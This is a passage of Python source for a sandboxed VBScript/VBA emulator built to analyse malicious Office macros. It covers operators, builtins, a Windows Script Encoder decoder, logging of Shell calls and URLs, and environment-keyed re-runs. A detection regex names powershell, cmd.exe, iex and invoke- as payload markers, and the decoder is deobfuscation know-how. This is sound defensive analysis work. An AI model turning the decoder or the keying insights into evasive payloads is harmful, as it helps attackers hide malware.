            return ~_vb_int(v)
        if tag == "neg":
            v = _vb_num(self.ev(node[1]))
            return -v
        if tag == "nothing":
            return VB_NOTHING
        if tag == "null":
            return VB_NULL
        if tag == "new":
            return self.new_object(node[1])
        if tag == "missing":
            return None
        raise _VbError(f"cannot evaluate {tag}")

    def binop(self, o: str, a: Any, b: Any) -> Any:
        if o == "&":
            r = _vb_str(a) + _vb_str(b)
            if len(r) > _VB_MAX_STR:
                raise _VbFatal("string memory cap reached")
            return r
        if o == "+":
            if isinstance(a, str) and isinstance(b, str):
                r = a + b
                if len(r) > _VB_MAX_STR:
                    raise _VbFatal("string memory cap reached")
                return r
            if a is None and isinstance(b, str):
                return b
            if b is None and isinstance(a, str):
                return a
            return _vb_num(a) + _vb_num(b)
        if o == "-":
            return _vb_num(a) - _vb_num(b)
        if o == "*":
            return _vb_num(a) * _vb_num(b)
        if o == "/":
            nb = _vb_num(b)
            if nb == 0:
                raise _VbError("Division by zero")
            return _vb_num(a) / nb
        if o in ("\\", "mod"):
            ia, ib = _vb_int(a), _vb_int(b)
            if ib == 0:
                raise _VbError("Division by zero")
            if o == "\\":
                q = abs(ia) // abs(ib)
                return q if (ia >= 0) == (ib >= 0) else -q
            r = abs(ia) % abs(ib)
            return r if ia >= 0 else -r
        if o == "^":
            try:
                r = _vb_num(a) ** _vb_num(b)
            except (OverflowError, ZeroDivisionError) as exc:
                raise _VbError("Overflow") from exc
            if isinstance(r, complex):
                raise _VbError("Invalid procedure call")
            return float(r)
        if o in ("and", "or", "xor", "eqv", "imp"):
            if isinstance(a, bool) and isinstance(b, bool):
                return {"and": a and b, "or": a or b, "xor": a != b, "eqv": a == b,
                        "imp": (not a) or b}[o]
            ia, ib = _vb_int(a), _vb_int(b)
            return {"and": ia & ib, "or": ia | ib, "xor": ia ^ ib, "eqv": ~(ia ^ ib),
                    "imp": (~ia) | ib}[o]
        if o == "is":
            return a is b or (a in (None, VB_NOTHING) and b in (None, VB_NOTHING))
        if o == "like":
            pat = ""
            for ch in _vb_str(b):
                pat += {"*": ".*", "?": ".", "#": r"\d"}.get(ch, re.escape(ch) if ch not in "[]!-" else ch)
            pat = pat.replace("[!", "[^")
            try:
                return re.fullmatch(pat, _vb_str(a), re.S) is not None
            except re.error:
                return False
        c = _vb_compare(a, b)
        return {"=": c == 0, "<>": c != 0, "<": c < 0, ">": c > 0, "<=": c <= 0, ">=": c >= 0}[o]

    # -- dynamic code
    def vb_execute(self, code: str, global_scope: bool) -> None:
        if len(self.evals) < _EMU_MAX_CAPTURE:
            self.evals.append(code[:1048576])
        if self.exec_depth >= 30:
            raise _VbError("Execute nesting too deep")
        self.exec_depth += 1
        saved = self.frames
        try:
            if global_scope:
                self.frames = []
            self.exec_block(self.hoist(self.parse(code)))
        finally:
            self.frames = saved
            self.exec_depth -= 1

    def vb_eval(self, code: str) -> Any:
        if len(self.evals) < _EMU_MAX_CAPTURE:
            self.evals.append(code[:1048576])
        p = _VbParser(_vb_tokenize(code))
        try:
            node = p.parse_expr()
        except _VbParseError as exc:
            raise _VbError(f"Eval syntax error: {exc}") from exc
        return self.ev(node)

    def rnd(self, arg: Any = None) -> float:
        if arg is not None:
            n = _vb_num(arg)
            if n == 0:
                return self.rnd_last
            if n < 0:
                self.rnd_state = int(abs(n) * 1000) & 0xFFFFFF
        self.rnd_state = (self.rnd_state * 0x43FD43FD + 0xC39EC3) & 0xFFFFFF
        self.rnd_last = self.rnd_state / float(1 << 24)
        return self.rnd_last

    # -- entry
    def run(self, code: str) -> str | None:
        """Run ``code``; returns a fatal error message or None."""
        error = None
        if getattr(self, "self_source", None) is None:
            self.self_source = code
        try:
            prog = self.hoist(self.parse(code))
            try:
                self.exec_block(prog)
            except _VbQuit:
                return None
            except _VbExit:
                pass
            if self.vba:
                entries = [n for n in _VB_AUTOEXEC if n in self.procs]
                if not entries:
                    entries = [n for n, p in self.procs.items() if _VB_EVENT_RE.search(n) and not p.params]
                for name in entries:
                    try:
                        self.call_proc_values(self.procs[name], [])
                    except _VbQuit:
                        break
        except _VbFatal as exc:
            error = str(exc)
        except RecursionError:
            error = "recursion too deep"
        return error


# --- builtins --------------------------------------------------------------------

def _vbb_arg(a: list, i: int, default: Any = None) -> Any:
    return a[i] if i < len(a) and a[i] is not None else default


def _vbb_chr(it: _VbInterp, a: list) -> str:
    n = _vb_int(_vbb_arg(a, 0, 0))
    if 0 <= n < 128:
        return chr(n)
    if 128 <= n <= 255:
        try:
            return bytes([n]).decode("cp1252")
        except UnicodeDecodeError:
            return chr(n)
    if -32768 <= n <= 65535:
        return chr(n & 0xFFFF)
    raise _VbError("Invalid procedure call (Chr)")


def _vbb_asc(it: _VbInterp, a: list) -> int:
    s = _vb_str(_vbb_arg(a, 0, ""))
    if not s:
        raise _VbError("Invalid procedure call (Asc)")
    o = ord(s[0])
    if o > 127:
        with contextlib.suppress(UnicodeEncodeError):
            return s[0].encode("cp1252")[0]
    return o


def _vbb_mid(it: _VbInterp, a: list) -> str:
    s = _vb_str(_vbb_arg(a, 0, ""))
    start = _vb_int(_vbb_arg(a, 1, 1))
    if start < 1:
        raise _VbError("Invalid procedure call (Mid)")
    if len(a) > 2 and a[2] is not None:
        n = _vb_int(a[2])
        return s[start - 1:start - 1 + max(0, n)]
    return s[start - 1:]


def _vbb_replace(it: _VbInterp, a: list) -> str:
    s = _vb_str(_vbb_arg(a, 0, ""))
    f = _vb_str(_vbb_arg(a, 1, ""))
    r = _vb_str(_vbb_arg(a, 2, ""))
    start = _vb_int(_vbb_arg(a, 3, 1))
    count = _vb_int(_vbb_arg(a, 4, -1))
    cmp = _vb_int(_vbb_arg(a, 5, 0))
    sub = s[max(0, start - 1):]
    if not f or count == 0:
        return sub
    if cmp == 1:
        return re.sub(re.escape(f), lambda m: r, sub, count=0 if count < 0 else count, flags=re.I)
    out = sub.replace(f, r, count if count > 0 else -1)
    if len(out) > _VB_MAX_STR:
        raise _VbFatal("string memory cap reached")
    return out


def _vbb_split(it: _VbInterp, a: list) -> _VbArray:
    s = _vb_str(_vbb_arg(a, 0, ""))
    d = _vb_str(_vbb_arg(a, 1, " "))
    count = _vb_int(_vbb_arg(a, 2, -1))
    cmp = _vb_int(_vbb_arg(a, 3, 0))
    if s == "":
        return _VbArray([-1])
    if d == "":
        return _VbArray(items=[s])
    if cmp == 1:
        parts = re.split(re.escape(d), s, maxsplit=0 if count < 0 else max(0, count - 1), flags=re.I)
    else:
        parts = s.split(d) if count < 0 else s.split(d, max(0, count - 1))
    return _VbArray(items=parts)


def _vbb_join(it: _VbInterp, a: list) -> str:
    arr = _vbb_arg(a, 0)
    if not isinstance(arr, _VbArray):
        raise _VbError("Type mismatch (Join)")
    return _vb_str(_vbb_arg(a, 1, " ")).join(_vb_str(x) for x in arr.flat())


def _vbb_instr(it: _VbInterp, a: list) -> Any:
    if len(a) >= 3:
        start, s1, s2, cmp = _vb_int(_vbb_arg(a, 0, 1)), a[1], a[2], _vb_int(_vbb_arg(a, 3, 0))
    else:
        start, s1, s2, cmp = 1, _vbb_arg(a, 0), _vbb_arg(a, 1), 0
    if s1 is VB_NULL or s2 is VB_NULL:
        return VB_NULL
    x, y = _vb_str(s1), _vb_str(s2)
    if start < 1:
        raise _VbError("Invalid procedure call (InStr)")
    if y == "":
        return start if start <= len(x) or not x else 0
    if cmp == 1:
        x, y = x.lower(), y.lower()
    return x.find(y, start - 1) + 1


def _vbb_instrrev(it: _VbInterp, a: list) -> int:
    x, y = _vb_str(_vbb_arg(a, 0, "")), _vb_str(_vbb_arg(a, 1, ""))
    start = _vb_int(_vbb_arg(a, 2, -1))
    if _vb_int(_vbb_arg(a, 3, 0)) == 1:
        x, y = x.lower(), y.lower()
    end = len(x) if start == -1 else start
    if not y:
        return end
    return x.rfind(y, 0, end) + 1


def _vbb_string(it: _VbInterp, a: list) -> str:
    n = _vb_int(_vbb_arg(a, 0, 0))
    if n < 0 or n > _VB_MAX_STR:
        raise _VbError("Invalid procedure call (String)")
    c = _vbb_arg(a, 1, " ")
    ch = chr(_vb_int(c) & 0xFFFF) if isinstance(c, (int, float)) and not isinstance(c, bool) else (_vb_str(c) or " ")[0]
    return ch * n


def _vbb_hex(it: _VbInterp, a: list, base: str = "X") -> str:
    v = _vbb_arg(a, 0, 0)
    if v is VB_NULL:
        return ""
    n = _vb_int(v)
    if n < 0:
        n += 0x10000 if n >= -32768 else (1 << 32)
    return format(n, base)


def _vbb_strconv(it: _VbInterp, a: list) -> Any:
    v = _vbb_arg(a, 0, "")
    mode = _vb_int(_vbb_arg(a, 1, 0))
    if mode & 64:
        if isinstance(v, (bytes, bytearray, _VbArray)):
            return _vb_to_bytes(v).decode("cp1252", "replace")
        return _vb_str(v)
    if mode & 128:
        return _vb_str(v).encode("cp1252", "replace")
    s = _vb_str(v)
    if mode & 3 == 1:
        return s.upper()
    if mode & 3 == 2:
        return s.lower()
    if mode & 3 == 3:
        return s.title()
    return s


def _vbb_callbyname(it: _VbInterp, a: list) -> Any:
    obj, name = _vbb_arg(a, 0), _vb_str(_vbb_arg(a, 1, ""))
    ctype = _vb_int(_vbb_arg(a, 2, 1))
    rest = list(a[3:])
    if not isinstance(obj, _VbObj):
        raise _VbError("Object required (CallByName)")
    it.log_obj(f"CallByName {obj.progid}.{name}")
    if ctype in (4, 8):
        obj.vb_let(name, rest[-1] if rest else None, rest[:-1])
        return None
    return obj.vb_call(name, rest)


def _vbb_unescape(it: _VbInterp, a: list) -> str:
    s = _vb_str(_vbb_arg(a, 0, ""))
    s = re.sub(r"%u([0-9A-Fa-f]{4})", lambda m: chr(int(m.group(1), 16)), s)
    return re.sub(r"%([0-9A-Fa-f]{2})", lambda m: chr(int(m.group(1), 16)), s)


def _vbb_escape(it: _VbInterp, a: list) -> str:
    out = []
    for ch in _vb_str(_vbb_arg(a, 0, "")):
        o = ord(ch)
        if ch.isalnum() and o < 128 or ch in "@*_+-./":
            out.append(ch)
        elif o < 256:
            out.append(f"%{o:02X}")
        else:
            out.append(f"%u{o:04X}")
    return "".join(out)


def _vbb_typename(v: Any) -> str:
    if v is None:
        return "Empty"
    if v is VB_NULL:
        return "Null"
    if v is VB_NOTHING:
        return "Nothing"
    if isinstance(v, bool):
        return "Boolean"
    if isinstance(v, int):
        return "Long" if not -32768 <= v <= 32767 else "Integer"
    if isinstance(v, float):
        return "Double"
    if isinstance(v, str):
        return "String"
    if isinstance(v, (bytes, bytearray)):
        return "Byte()"
    if isinstance(v, _VbArray):
        return "Variant()"
    if isinstance(v, _VbObj):
        return v.progid.split(".")[-1]
    return "Object"


def _vbb_vartype(v: Any) -> int:
    t = _vbb_typename(v)
    return {"Empty": 0, "Null": 1, "Integer": 2, "Long": 3, "Double": 5, "String": 8, "Boolean": 11,
            "Byte()": 8209, "Variant()": 8204, "Nothing": 9}.get(t, 9)


def _vbb_isnumeric(v: Any) -> bool:
    if isinstance(v, (int, float)):
        return True
    if isinstance(v, str):
        try:
            _vb_num(v)
            return v.strip() != "" and v.strip().lower() not in ("true", "false")
        except _VbError:
            return False
    return False


def _vbb_round(it: _VbInterp, a: list) -> Any:
    x = _vb_num(_vbb_arg(a, 0, 0))
    n = _vb_int(_vbb_arg(a, 1, 0))
    r = round(float(x), n)
    return int(r) if n == 0 else r


def _vbb_shell(it: _VbInterp, a: list) -> int:
    it.log_obj("Shell")
    it.add_run(_vb_str(_vbb_arg(a, 0, "")))
    return 4242


def _vbb_environ(it: _VbInterp, a: list) -> str:
    v = _vbb_arg(a, 0, "")
    if isinstance(v, (int, float)) and not isinstance(v, bool):
        it.env_reads.add("env:*")
        items = list(it.env.items())
        i = _vb_int(v) - 1
        return f"{items[i][0]}={items[i][1]}" if 0 <= i < len(items) else ""
    return it.env_get(_vb_str(v))


def _vbb_val(it: _VbInterp, a: list) -> Any:
    s = _vb_str(_vbb_arg(a, 0, "")).replace(" ", "")
    m = re.match(r"^&[hH]([0-9A-Fa-f]+)", s)
    if m:
        return int(m.group(1), 16)
    m = re.match(r"^[-+]?(\d+\.?\d*|\.\d+)([eE][-+]?\d+)?", s)
    if not m:
        return 0
    f = float(m.group(0))
    return int(f) if f.is_integer() else f


def _vbb_filter(it: _VbInterp, a: list) -> _VbArray:
    arr = _vbb_arg(a, 0)
    s = _vb_str(_vbb_arg(a, 1, ""))
    inc = _vb_bool(_vbb_arg(a, 2, True))
    if not isinstance(arr, _VbArray):
        raise _VbError("Type mismatch (Filter)")
    return _VbArray(items=[x for x in arr.flat() if (s in _vb_str(x)) == inc])


def _vbb_math(fn: Callable[[float], float]) -> Callable[[_VbInterp, list], float]:
    def _f(it: _VbInterp, a: list) -> float:
        try:
            return fn(float(_vb_num(_vbb_arg(a, 0, 0))))
        except (ValueError, OverflowError) as exc:
            raise _VbError("Invalid procedure call") from exc
    return _f


_VB_NOW = "1/1/2026 12:00:00 PM"
_VB_DEFAULT_DATE = (2026, 1, 1)
#: LCID -> Application.International(xlCountryCode) telephone country code
_VB_LCID_COUNTRY = {1033: 1, 2057: 44, 1049: 7, 1031: 49, 1036: 33, 1041: 81, 2052: 86, 1046: 55,
                    1040: 39, 1034: 34, 1045: 48, 1055: 90, 1042: 82, 1058: 380}


def _vbb_dstr(it: _VbInterp) -> str:
    d = it.env_dt()
    return f"{d.month}/{d.day}/{d.year}"


def _vbb_tstr(it: _VbInterp) -> str:
    t = int(it.now_seconds())
    h, m, sec = t // 3600, t // 60 % 60, t % 60
    return f"{(h % 12) or 12}:{m:02d}:{sec:02d} {'PM' if h >= 12 else 'AM'}"


_VB_TIME_RE = re.compile(r"(?i)(?:(\d{1,2})/(\d{1,2})/(\d{2,4}))?\s*(?:(\d{1,2}):(\d{2})(?::(\d{2}))?\s*([AP]M)?)?")


def _vbb_parse_dt(v: Any) -> float | None:
    """Seconds for a VB date/time string (``m/d/yyyy h:mm:ss AM``) or a number of days."""
    if isinstance(v, (int, float)) and not isinstance(v, bool):
        return float(v) * 86400.0
    m = _VB_TIME_RE.fullmatch(_vb_str(v).strip())
    if not m or not (m.group(1) or m.group(4)):
        return None
    days = 0.0
    if m.group(1):
        with contextlib.suppress(ValueError):
            y = int(m.group(3))
            days = float(_vb_datetime.date(y + 2000 if y < 100 else y, int(m.group(1)), int(m.group(2))).toordinal())
    secs = 0.0
    if m.group(4):
        h = int(m.group(4)) % 12 if m.group(7) else int(m.group(4))
        if (m.group(7) or "").upper() == "PM":
            h += 12
        secs = h * 3600 + int(m.group(5)) * 60 + int(m.group(6) or 0)
    return days * 86400.0 + secs


def _vbb_tpart(it: _VbInterp, a: list, which: int) -> int:
    v = _vbb_arg(a, 0)
    t = _vbb_parse_dt(v) if v is not None else None
    t = int(it.now_seconds() if t is None else t % 86400)
    return (t // 3600, t // 60 % 60, t % 60)[which]


_VB_DATEDIFF_UNITS = {"s": 1, "n": 60, "h": 3600, "d": 86400, "y": 86400, "w": 604800, "ww": 604800}


def _vbb_datediff(it: _VbInterp, a: list) -> int:
    """DateDiff for second/minute/hour/day units on VB date strings (else 0)."""
    unit = _vb_str(_vbb_arg(a, 0, "")).lower()
    t1, t2 = _vbb_parse_dt(_vbb_arg(a, 1, "")), _vbb_parse_dt(_vbb_arg(a, 2, ""))
    if t1 is None or t2 is None or unit not in _VB_DATEDIFF_UNITS:
        return 0
    return int((t2 - t1) // _VB_DATEDIFF_UNITS[unit])


#: VB Weekday(): vbSunday = 1
def _vbb_weekday(it: _VbInterp, a: list) -> int:
    return it.env_dt().isoweekday() % 7 + 1


def _vbb_getlocale(it: _VbInterp, a: list) -> int:
    it.env_reads.add("lcid")
    return it.lcid

_VB_BUILTINS: dict[str, Callable[[_VbInterp, list], Any]] = {
    "chr": _vbb_chr, "chrw": lambda it, a: chr(_vb_int(_vbb_arg(a, 0, 0)) & 0xFFFF),
    "chrb": lambda it, a: chr(_vb_int(_vbb_arg(a, 0, 0)) & 0xFF),
    "asc": _vbb_asc, "ascw": lambda it, a: ord((_vb_str(_vbb_arg(a, 0, "")) or "\x00")[0]),
    "ascb": lambda it, a: ord((_vb_str(_vbb_arg(a, 0, "")) or "\x00")[0]) & 0xFF,
    "mid": _vbb_mid, "midb": _vbb_mid,
    "left": lambda it, a: _vb_str(_vbb_arg(a, 0, ""))[: max(0, _vb_int(_vbb_arg(a, 1, 0)))],
    "right": lambda it, a: (lambda s, n: s[-n:] if n > 0 else "")(_vb_str(_vbb_arg(a, 0, "")), _vb_int(_vbb_arg(a, 1, 0))),
    "len": lambda it, a: 0 if _vbb_arg(a, 0) is None else len(_vb_to_bytes(a[0])) if isinstance(a[0], (bytes, bytearray)) else len(_vb_str(a[0])),
    "lenb": lambda it, a: len(_vb_to_bytes(a[0])) if a and isinstance(a[0], (bytes, bytearray)) else 2 * len(_vb_str(_vbb_arg(a, 0, ""))),
    "replace": _vbb_replace, "strreverse": lambda it, a: _vb_str(_vbb_arg(a, 0, ""))[::-1],
    "split": _vbb_split, "join": _vbb_join, "instr": _vbb_instr, "instrrev": _vbb_instrrev,
    "instrb": _vbb_instr,
    "ucase": lambda it, a: _vb_str(_vbb_arg(a, 0, "")).upper(),
    "lcase": lambda it, a: _vb_str(_vbb_arg(a, 0, "")).lower(),
    "trim": lambda it, a: _vb_str(_vbb_arg(a, 0, "")).strip(" "),
    "ltrim": lambda it, a: _vb_str(_vbb_arg(a, 0, "")).lstrip(" "),
    "rtrim": lambda it, a: _vb_str(_vbb_arg(a, 0, "")).rstrip(" "),
    "space": lambda it, a: _vbb_string(it, [_vbb_arg(a, 0, 0), " "]), "string": _vbb_string,
    "cstr": lambda it, a: _vb_str(_vbb_arg(a, 0)),
    "cint": lambda it, a: _vb_round(_vb_num(_vbb_arg(a, 0, 0))),
    "clng": lambda it, a: _vb_round(_vb_num(_vbb_arg(a, 0, 0))),
    "clnglng": lambda it, a: _vb_round(_vb_num(_vbb_arg(a, 0, 0))),
    "cbyte": lambda it, a: _vb_round(_vb_num(_vbb_arg(a, 0, 0))) & 0xFF,
    "cdbl": lambda it, a: float(_vb_num(_vbb_arg(a, 0, 0))),
    "csng": lambda it, a: float(_vb_num(_vbb_arg(a, 0, 0))),
    "cdec": lambda it, a: float(_vb_num(_vbb_arg(a, 0, 0))),
    "ccur": lambda it, a: float(_vb_num(_vbb_arg(a, 0, 0))),
    "cbool": lambda it, a: _vb_bool(_vbb_arg(a, 0)), "cvar": lambda it, a: _vbb_arg(a, 0),
    "cdate": lambda it, a: _vb_str(_vbb_arg(a, 0, "")),
    "int": lambda it, a: math.floor(_vb_num(_vbb_arg(a, 0, 0))),
    "fix": lambda it, a: math.trunc(_vb_num(_vbb_arg(a, 0, 0))),
    "abs": lambda it, a: abs(_vb_num(_vbb_arg(a, 0, 0))),
    "sgn": lambda it, a: (lambda x: (x > 0) - (x < 0))(_vb_num(_vbb_arg(a, 0, 0))),
    "sqr": _vbb_math(math.sqrt), "exp": _vbb_math(math.exp), "log": _vbb_math(math.log),
    "sin": _vbb_math(math.sin), "cos": _vbb_math(math.cos), "tan": _vbb_math(math.tan),
    "atn": _vbb_math(math.atan),
    "hex": _vbb_hex, "oct": lambda it, a: _vbb_hex(it, a, "o"),
    "array": lambda it, a: _VbArray(items=list(a)),
    "ubound": lambda it, a: (a[0].ubound(_vb_int(_vbb_arg(a, 1, 1))) if a and isinstance(a[0], _VbArray)
                             else (len(a[0]) - 1 if a and isinstance(a[0], (bytes, bytearray))
                                   else (_ for _ in ()).throw(_VbError("Type mismatch (UBound)")))),
    "lbound": lambda it, a: 0,
    "isarray": lambda it, a: isinstance(_vbb_arg(a, 0), (_VbArray, bytes, bytearray)),
    "isnumeric": lambda it, a: _vbb_isnumeric(_vbb_arg(a, 0)),
    "isempty": lambda it, a: _vbb_arg(a, 0) is None, "isnull": lambda it, a: _vbb_arg(a, 0) is VB_NULL,
    "isobject": lambda it, a: isinstance(_vbb_arg(a, 0), _VbObj) or _vbb_arg(a, 0) is VB_NOTHING,
    "isdate": lambda it, a: False, "ismissing": lambda it, a: _vbb_arg(a, 0) is None,
    "typename": lambda it, a: _vbb_typename(_vbb_arg(a, 0)),
    "vartype": lambda it, a: _vbb_vartype(_vbb_arg(a, 0)),
    "eval": lambda it, a: it.vb_eval(_vb_str(_vbb_arg(a, 0, ""))),
    "execute": lambda it, a: it.vb_execute(_vb_str(_vbb_arg(a, 0, "")), False),
    "executeglobal": lambda it, a: it.vb_execute(_vb_str(_vbb_arg(a, 0, "")), True),
    "createobject": lambda it, a: it.create_object(_vb_str(_vbb_arg(a, 0, ""))),
    "getobject": lambda it, a: it.get_object(_vb_str(_vbb_arg(a, 0, "")) or _vb_str(_vbb_arg(a, 1, ""))),
    "environ": _vbb_environ,
    "now": lambda it, a: _vbb_dstr(it) + " " + _vbb_tstr(it), "date": lambda it, a: _vbb_dstr(it),
    "time": lambda it, a: _vbb_tstr(it),
    "timer": lambda it, a: round(it.now_seconds(), 2), "year": lambda it, a: it.env_dt().year,
    "month": lambda it, a: it.env_dt().month,
    "day": lambda it, a: it.env_dt().day, "hour": lambda it, a: _vbb_tpart(it, a, 0),
    "minute": lambda it, a: _vbb_tpart(it, a, 1), "second": lambda it, a: _vbb_tpart(it, a, 2),
    "weekday": _vbb_weekday, "dateadd": lambda it, a: _vb_str(_vbb_arg(a, 2, _VB_NOW)),
    "datediff": _vbb_datediff, "dateserial": lambda it, a: "1/1/2026", "timeserial": lambda it, a: "12:00:00 PM",
    "datevalue": lambda it, a: _vb_str(_vbb_arg(a, 0, "")), "timevalue": lambda it, a: _vb_str(_vbb_arg(a, 0, "")),
    "formatdatetime": lambda it, a: _vb_str(_vbb_arg(a, 0, "")), "monthname": lambda it, a: "January",
    "weekdayname": lambda it, a: "Thursday",
    "rnd": lambda it, a: it.rnd(_vbb_arg(a, 0)), "randomize": lambda it, a: None, "round": _vbb_round,
    "strconv": _vbb_strconv, "shell": _vbb_shell, "callbyname": _vbb_callbyname,
    "msgbox": lambda it, a: (it.output.append(_vb_str(_vbb_arg(a, 0, ""))), 1)[1],
    "inputbox": lambda it, a: "", "escape": _vbb_escape, "unescape": _vbb_unescape,
    "strcomp": lambda it, a: _vb_compare(_vb_str(_vbb_arg(a, 0, "")), _vb_str(_vbb_arg(a, 1, "")),
                                         _vb_int(_vbb_arg(a, 2, 0)) == 1),
    "filter": _vbb_filter,
    "rgb": lambda it, a: (_vb_int(_vbb_arg(a, 0, 0)) & 255) | ((_vb_int(_vbb_arg(a, 1, 0)) & 255) << 8) |
    ((_vb_int(_vbb_arg(a, 2, 0)) & 255) << 16),
    "format": lambda it, a: _vb_str(_vbb_arg(a, 0, "")), "formatnumber": lambda it, a: _vb_str(_vbb_arg(a, 0, "")),
    "formatcurrency": lambda it, a: _vb_str(_vbb_arg(a, 0, "")),
    "formatpercent": lambda it, a: _vb_str(_vbb_arg(a, 0, "")),
    "iif": lambda it, a: _vbb_arg(a, 1) if _vb_bool(_vbb_arg(a, 0)) else _vbb_arg(a, 2),
    "val": _vbb_val, "doevents": lambda it, a: 0, "setlocale": _vbb_getlocale, "getlocale": _vbb_getlocale,
    "scriptengine": lambda it, a: "VBScript", "scriptenginemajorversion": lambda it, a: 5,
    "scriptengineminorversion": lambda it, a: 8, "scriptenginebuildversion": lambda it, a: 16384,
    "loadpicture": lambda it, a: _VbGeneric(it, "Picture"),
    "getref": lambda it, a: _VbFuncRef(it, _vb_str(_vbb_arg(a, 0, ""))),
}


# --- Windows Script Encoder (VBE / JSE) ------------------------------------------
# The three substitution tables are indexed by (char code - 9) for 0x09..0x7F;
# the 64-entry pick sequence chooses the table for each successive ASCII char.

_WSE_TABLES = (
    "WJ\x0b\x0cJ\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f.GzVBj/&IA42[vrC89pEhqO\tbD#uJ~J^@wJa]\"KoN;LPg*}tT+-,0nkf5%!dMRc?{x)(sY3\x7fmUS|:_eFX1ilZH'\\=$y7`Q 6",
    "nL\x0b\x0cL\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f-uR`q^I\\b})6 |z\x7fkc3+hQfv1dTCL:L~LE,*t'7DyY/o&rj9{?8wgSG4x]0#Z[lHUpi.L!$NP\tVs5aKX;W\"mM%(FJ2A=_OBe",
    "{A\x0b\x0cA\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f20!)[83=X:5e9\\VsfNEkbYx^}JmqA`AS@B'Hru17MR\"TjGd- \x7f.L]~loytC&v%$+(#A4\t*D?w;UiacPgQIOFh|6pnz/_KZ,W",
)
_WSE_PICK = (0, 1, 2, 0, 1, 2, 1, 2, 2, 1, 2, 1, 0, 2, 1, 2, 0, 2, 1, 2, 0, 0, 1, 2, 2, 1, 0, 2, 1, 2, 2, 1,
             0, 0, 2, 1, 2, 1, 2, 0, 2, 0, 0, 1, 2, 0, 2, 1, 0, 2, 1, 2, 0, 0, 1, 2, 2, 0, 0, 1, 2, 0, 2, 1)
_WSE_UNESCAPE = {"@&": "\n", "@#": "\r", "@*": ">", "@!": "<", "@$": "@"}
_WSE_BLOCK_RE = re.compile(r"#@~\^[ -~]{6}==(.*?)[ -~]{6}==\^#~@", re.S)


def _wse_decode_body(body: str) -> str:
    body = re.sub(r"@[&#*!$]", lambda m: _WSE_UNESCAPE[m.group(0)], body)
    out: list[str] = []
    idx = -1
    for ch in body:
        c = ord(ch)
        if c < 128:
            idx += 1
        if (c == 9 or 31 < c < 128) and c not in (60, 62, 64):
            ch = _WSE_TABLES[_WSE_PICK[idx % 64]][c - 9]
        out.append(ch)
    return "".join(out)


@provide("vbe_decode")
def vbe_decode(text: str) -> str:
    """Decode every Windows Script Encoder block (``#@~^...==^#~@``) in ``text``.

    Text outside the encoded blocks is kept, so HTA/WSF wrappers survive.
    """
    if not text or "#@~^" not in text:
        return text
    return _WSE_BLOCK_RE.sub(lambda m: _wse_decode_body(m.group(1)), text)


@provide("jse_decode")
def jse_decode(text: str) -> str:
    """Decode JScript.Encode scripts (same Windows Script Encoder algorithm)."""
    return vbe_decode(text)


# --- service + engines -----------------------------------------------------------

@provide("vbs_emulate")
def vbs_emulate(code: str, timeout_s: float | None = None, vba: bool = False, host: str | None = None,
                max_steps: int | None = None, env: dict | None = None) -> dict:
    """Emulate VBScript (or VBA with ``vba=True``) in our Python interpreter.

    Returns ``{evals, runs, urls, files: [{path, data_b64}], objects, output,
    error}`` plus ``warnings`` (skipped statements / runtime errors).  VBE
    input is decoded first.  Never touches the host.  ``env`` overrides the
    fake environment: ``{"vars": {NAME: value}, "date": (y, m, d),
    "office": "16.0", "lcid": 1033}``; ``env_reads`` lists what was read.
    """
    res = emu_empty_result()
    timeout = float(timeout_s or LIMITS["emulator_timeout_s"])
    code = code or ""
    if "#@~^" in code:
        code = vbe_decode(code)
    t0 = time.monotonic()
    it = _VbInterp(timeout, int(max_steps or 3_000_000), vba=vba, host=host, env=env)
    try:
        res["error"] = it.run(code)
    except Exception as exc:  # noqa: BLE001 - emulator must never raise
        res["error"] = f"interpreter failure: {type(exc).__name__}: {exc}"[:300]
    res["evals"] = _emu_dedupe(it.evals)
    res["runs"] = _emu_dedupe(it.runs)
    res["urls"] = _emu_dedupe(it.urls + emu_urls_in(it.runs + it.evals))
    res["objects"] = _emu_dedupe(it.objects)
    res["output"] = it.output[:_EMU_MAX_CAPTURE]
    res["files"] = [{"path": p, "data_b64": base64.b64encode(d).decode()} for p, d in it.files.values()]
    res["warnings"] = it.warnings[:100]
    res["steps"] = it.steps
    res["env_reads"] = sorted(it.env_reads)
    res["duration_ms"] = int((time.monotonic() - t0) * 1000)
    return res


# --- environment-keyed decoding (research item 18) --------------------------
# Source: SYMBEXCEL (Ruaro, Pagani, Fratantonio, Vigna; IEEE S&P 2022,
# doi:10.1109/SP46214.2022.9833765) showed that Office macro payloads are often
# keyed on the victim environment (date, Office version, locale, user name) so
# a concrete emulator with one fixed environment decodes garbage.  SYMBEXCEL
# solves the key symbolically; we use the cheap concrete approximation: when
# the script read the environment and the first run's output fails validation,
# re-run with a bounded set of plausible alternatives, one dimension at a time,
# and keep the first environment whose output validates.

_VBS_KEY_SIGNAL_RE = re.compile(r"(?i)\b(xor|chrw?|ascw?|mid|strreverse|replace|split)\b")
_VBS_VALID_RE = re.compile(r"(?i)\b(createobject|wscript|powershell|https?://|cmd(?:\.exe)?|echo|msgbox|shell|"
                           r"dim|function|sub|execute|run|exec|getobject|write-host|iex|invoke-)\b")
_VBS_ENV_USERS = ("Administrator", "admin", "user", "John", "Owner")
_VBS_ENV_OFFICE = ("15.0", "14.0", "12.0", "16.0")
_VBS_ENV_LCIDS = (1049, 1031, 1036, 2057, 1041, 2052, 1046, 1040, 1034, 1045, 1055, 1042, 1058)


def _vbs_text_valid(text: str) -> bool:
    """Printable, script- or command-looking text (decode succeeded)."""
    t = (text or "").strip()
    if len(t) < 4:
        return False
    printable = sum(1 for ch in t if ch.isprintable() or ch in "\r\n\t")
    return printable / len(t) >= 0.97 and bool(_VBS_VALID_RE.search(t))


def vbs_result_valid(res: dict) -> bool:
    """True when an emulation produced at least one plausible decoded artefact."""
    if res.get("urls"):
        return True
    return any(_vbs_text_valid(t) for t in list(res.get("runs", [])) + list(res.get("evals", []))
               + list(res.get("output", [])))


def _vbs_env_candidates(reads: list[str]) -> list[tuple[str, dict]]:
    """Alternative environments for the dimensions the script actually read."""
    out: list[tuple[str, dict]] = []
    rs = set(reads)
    if "date" in rs:
        today = _vb_datetime.date.today()
        days = [today + _vb_datetime.timedelta(days=i) for i in range(7)]
        days += [_vb_datetime.date(today.year, today.month, d) for d in (1, 15)]
